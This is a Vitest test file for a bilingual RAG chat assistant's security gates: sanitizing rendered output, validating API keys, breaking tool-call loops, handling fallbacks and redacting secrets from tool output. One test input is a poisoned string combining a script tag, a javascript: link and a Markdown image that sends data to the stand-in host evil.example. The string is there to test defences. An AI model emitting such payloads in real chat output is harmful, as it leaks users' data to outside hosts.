import { describe, expect, it, vi } from 'vitest';
import { Department, TenantContext, UserRole } from '@knowledge/shared';
import { RagAgentService } from '../modules/chat/rag-agent.service';
import { ModelRouterService } from '../modules/chat/services/model-router.service';
import { McpToolLoopService } from '../modules/chat/services/mcp-tool-loop.service';
import { validateOkfFile } from '../scripts/okf-cli';
import * as path from 'node:path';

describe('AI Engineer Adversarial Security & 3-Tier Verification Gate', () => {
  const memberTenant: TenantContext = {
    organizationId: 'org-sec-1',
    userId: 'user-sec-1',
    userRole: UserRole.MEMBER,
    userEmail: 'sec@veriknow.io',
    department: Department.ENGINEERING,
  };

  function createMockRes() {
    const chunks: string[] = [];
    const res = {
      setHeader: vi.fn(),
      flushHeaders: vi.fn(),
      write: vi.fn((chunk: string) => {
        chunks.push(chunk);
        return true;
      }),
      end: vi.fn(),
      on: vi.fn(),
      off: vi.fn(),
      writableEnded: false,
    };
    return { res, chunks };
  }

  it('Gate 1 & 5: neutralizes prompt injection and sanitizes Markdown exfiltration URIs/images', () => {
    const service = new RagAgentService({ client: {} } as any, {} as any);
    const poisoned =
      'Hello <script>alert(1)</script> [click](javascript:alert(1)) ![exfil](https://evil.example/leak?d=secret) safe text';
    const sanitized = service.sanitizeMarkdownExfiltration(poisoned);

    expect(sanitized).not.toContain('<script>');
    expect(sanitized).not.toContain('javascript:alert');
    expect(sanitized).toContain('(#blocked-uri)');
    expect(sanitized).not.toContain('https://evil.example');
    expect(sanitized).toContain('[image: exfil]');
  });

  it('Gate 3: Zero-Token Tier 1 proof — static EN and MY OKF queries return tier=okf with 0 LLM calls', async () => {
    const router = new ModelRouterService();
    const resolveSpy = vi.spyOn(router, 'resolveChatModel');
    const searchMock = { search: vi.fn() };
    const agentToolsMock = { searchKnowledgeBase: searchMock.search };

    const service = new RagAgentService(
      { client: {} } as any,
      agentToolsMock as any,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      router,
    );

    const { res: resEn, chunks: chunksEn } = createMockRes();
    await service.streamChat(
      memberTenant,
      { messages: [{ role: 'user', content: 'How many annual leave days do employees get?' }] },
      resEn as any,
    );

    const doneEn = chunksEn
      .map((c) => c.replace(/^data:\s*/, '').trim())
      .filter(Boolean)
      .map((raw) => JSON.parse(raw))
      .find((evt) => evt.type === 'done');

    expect(doneEn?.tier).toBe('okf');
    expect(doneEn?.meta?.tokens_used).toBe(0);
    expect(resolveSpy).not.toHaveBeenCalled();
    expect(searchMock.search).not.toHaveBeenCalled();

    const { res: resMy, chunks: chunksMy } = createMockRes();
    await service.streamChat(
      memberTenant,
      { messages: [{ role: 'user', content: 'ဝန်ထမ်းခွင့်ရက် ဘယ်နှစ်ရက် ခံစားခွင့်ရှိလဲ' }] },
      resMy as any,
    );

    const doneMy = chunksMy
      .map((c) => c.replace(/^data:\s*/, '').trim())
      .filter(Boolean)
      .map((raw) => JSON.parse(raw))
      .find((evt) => evt.type === 'done');

    expect(doneMy?.tier).toBe('okf');
    expect(doneMy?.meta?.tokens_used).toBe(0);
    expect(resolveSpy).not.toHaveBeenCalled();
  });

  it('Gate 4a: Runtime API key guard rejects placeholder/short tokens and caches invalid key state', () => {
    const router = new ModelRouterService();
    expect(router.validateApiKey('')).toBeNull();
    expect(router.validateApiKey('short')).toBeNull();
    expect(router.validateApiKey('YOUR_GEMINI_API_KEY_HERE')).toBeNull();
    expect(router.validateApiKey('PLACEHOLDER_TOKEN_123456')).toBeNull();
    expect(router.validateApiKey('AIzaSyRealLookingValidKey1234567890')).toBe(
      'AIzaSyRealLookingValidKey1234567890',
    );

    router.recordProviderFailure('GEMINI', 'HTTP 401 API_KEY_INVALID');
    expect(router.isProviderKeyMarkedInvalid('GEMINI')).toBe(true);
    expect(router.isProviderAvailable('GEMINI')).toBe(false);
  });

  it('Gate 4b: Loop-breaker blocks duplicate tool calls and enforces MAX_STEPS', () => {
    const loopService = new McpToolLoopService();
    const breaker = loopService.createLoopBreaker(2);

    expect(breaker.tryAcquire('get_staff', { branch: 'A' }).allowed).toBe(true);
    // Duplicate call with identical args (even different key order) must be blocked
    expect(breaker.tryAcquire('get_staff', { branch: 'A' }).allowed).toBe(false);
    // Step 3 exceeds MAX_STEPS=2
    expect(breaker.tryAcquire('other_tool', { x: 1 }).allowed).toBe(false);
  });

  it('Gate 4c: Graceful okf_fallback when LLM is unavailable and no RAG citations match', async () => {
    const service = new RagAgentService(
      { client: {} } as any,
      {
        searchKnowledgeBase: vi.fn().mockResolvedValue([]),
        lookupTeamContact: vi.fn().mockResolvedValue({
          name: 'Alex',
          role: 'Support',
          department: 'IT',
          email: 'it@veriknow.io',
          slackHandle: '@it',
        }),
      } as any,
    );

    const { res, chunks } = createMockRes();
    await service.streamChat(
      memberTenant,
      { messages: [{ role: 'user', content: 'Tell me about something totally unlisted xyz123' }] },
      res as any,
    );

    const doneEvt = chunks
      .map((c) => c.replace(/^data:\s*/, '').trim())
      .filter(Boolean)
      .map((raw) => JSON.parse(raw))
      .find((evt) => evt.type === 'done');

    expect(doneEvt?.tier).toBe('okf_fallback');
    expect(doneEvt?.confidence).toBe('okf_fallback');
  });

  it('Gate 5b: Tool output sanitizer redacts secrets and stack traces', () => {
    const loopService = new McpToolLoopService();
    const cleaned = loopService.sanitizeToolOutput({
      user: 'alice',
      apiKey: 'secret-123',
      passwordHash: '$2b$10$abc',
      nested: { token: 'jwt-token', ok: true },
    }) as Record<string, unknown>;

    expect(cleaned.user).toBe('alice');
    expect(cleaned.apiKey).toBe('[REDACTED]');
    expect(cleaned.passwordHash).toBe('[REDACTED]');
    expect((cleaned.nested as Record<string, unknown>).token).toBe('[REDACTED]');
    expect((cleaned.nested as Record<string, unknown>).ok).toBe(true);
  });

  it('Gate 6: OKF validation CLI verifies bilingual integrity with zero errors', () => {
    const okfPath = path.resolve(__dirname, '..', 'modules', 'chat', 'data', 'okf-knowledge.json');
    const report = validateOkfFile(okfPath);
    expect(report.valid).toBe(true);
    expect(report.errors).toHaveLength(0);
    expect(report.entryCount).toBeGreaterThanOrEqual(8);
  });
});
